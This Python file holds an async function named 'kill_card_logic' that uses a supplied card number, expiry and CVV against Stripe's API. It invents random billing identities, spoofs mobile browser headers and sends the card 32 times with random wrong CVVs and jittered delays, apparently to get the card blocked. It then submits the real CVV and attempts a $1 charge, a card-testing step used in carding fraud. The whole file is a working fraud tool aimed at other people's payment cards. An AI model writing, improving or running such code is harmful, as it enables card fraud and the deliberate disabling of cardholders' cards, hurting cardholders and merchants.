import aiohttp
import asyncio
import random
import uuid

async def kill_card_logic(cc, mes, ano, cvv):
    try:
        # Generate random user details
        guid = str(uuid.uuid4())
        muid = str(uuid.uuid4())
        sid = str(uuid.uuid4())
        
        # Random email
        random_num = random.randint(1000, 99999)
        email = f"user{random_num}{random.choice(['@gmail.com', '@yahoo.com', '@outlook.com'])}"
        
        # Random name
        first_names = ['John', 'David', 'Michael', 'James', 'Robert', 'William', 'Richard', 'Thomas']
        last_names = ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller', 'Davis']
        name = f"{random.choice(first_names)} {random.choice(last_names)}"
        
        # Random address
        street_num = random.randint(100, 9999)
        streets = ['Main St', 'Oak Ave', 'Maple Dr', 'Cedar Ln', 'Pine Rd', 'Elm St']
        address = f"{street_num} {random.choice(streets)}"
        
        cities = ['New York', 'Los Angeles', 'Chicago', 'Houston', 'Phoenix', 'Philadelphia']
        states = ['NY', 'CA', 'IL', 'TX', 'AZ', 'PA']
        zips = ['10001', '90001', '60601', '77001', '85001', '19101']
        
        idx = random.randint(0, len(cities)-1)
        city = cities[idx]
        state = states[idx]
        zipcode = zips[idx]
        
        # Stripe key (public test key - this is a placeholder, needs real key)
        stripe_key = "pk_test_51IK8KECy7gKATUV9t1d0t32P2r0P54BYaeaROb0vL6VdMJzkTpvZc6sIx1W7bKXwEWiH7iQT3gZENUMkYrdvlTte00PxlESxxt"
        
        # First, create payment method
        headers = {
            'authority': 'api.stripe.com',
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'referer': 'https://js.stripe.com/',
            'sec-ch-ua': '"Not_A Brand";v="8", "Chromium";v="120"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        }
        
        data = {
            'type': 'card',
            'billing_details[name]': name,
            'billing_details[email]': email,
            'billing_details[address][city]': city,
            'billing_details[address][country]': 'US',
            'billing_details[address][line1]': address,
            'billing_details[address][postal_code]': zipcode,
            'billing_details[address][state]': state,
            'card[number]': cc,
            'card[cvc]': cvv,
            'card[exp_month]': mes,
            'card[exp_year]': ano,
            'guid': guid,
            'muid': muid,
            'sid': sid,
            'referrer': 'https://example.com',
            'time_on_page': str(random.randint(10000, 99999)),
            'key': stripe_key
        }
        
        async with aiohttp.ClientSession() as session:
            # Try to create payment method with wrong CVV first (32 times)
            for i in range(32):
                wrong_cvv = str(random.randint(100, 999))
                data['card[cvc]'] = wrong_cvv
                try:
                    async with session.post('https://api.stripe.com/v1/payment_methods', 
                                          data=data, 
                                          headers=headers,
                                          timeout=aiohttp.ClientTimeout(total=10)) as resp:
                        await resp.json()
                except:
                    pass
                await asyncio.sleep(random.uniform(0.5, 1.5))
            
            # Now try with real CVV
            data['card[cvc]'] = cvv
            async with session.post('https://api.stripe.com/v1/payment_methods', 
                                  data=data, 
                                  headers=headers,
                                  timeout=aiohttp.ClientTimeout(total=10)) as resp:
                result = await resp.json()
            
            if 'id' in result:
                # Try to charge the card
                charge_data = {
                    'amount': '100',  # $1.00
                    'currency': 'usd',
                    'payment_method': result['id'],
                    'confirm': 'true',
                    'billing_details[name]': name,
                    'billing_details[email]': email,
                    'billing_details[address][city]': city,
                    'billing_details[address][country]': 'US',
                    'billing_details[address][line1]': address,
                    'billing_details[address][postal_code]': zipcode,
                    'billing_details[address][state]': state,
                }
                
                async with session.post('https://api.stripe.com/v1/payment_intents',
                                      data=charge_data,
                                      auth=aiohttp.BasicAuth(stripe_key, ''),
                                      timeout=aiohttp.ClientTimeout(total=10)) as charge_resp:
                    charge_result = await charge_resp.json()
                    return charge_result
            
            return result
            
    except Exception as e:
        return {"error": str(e)}

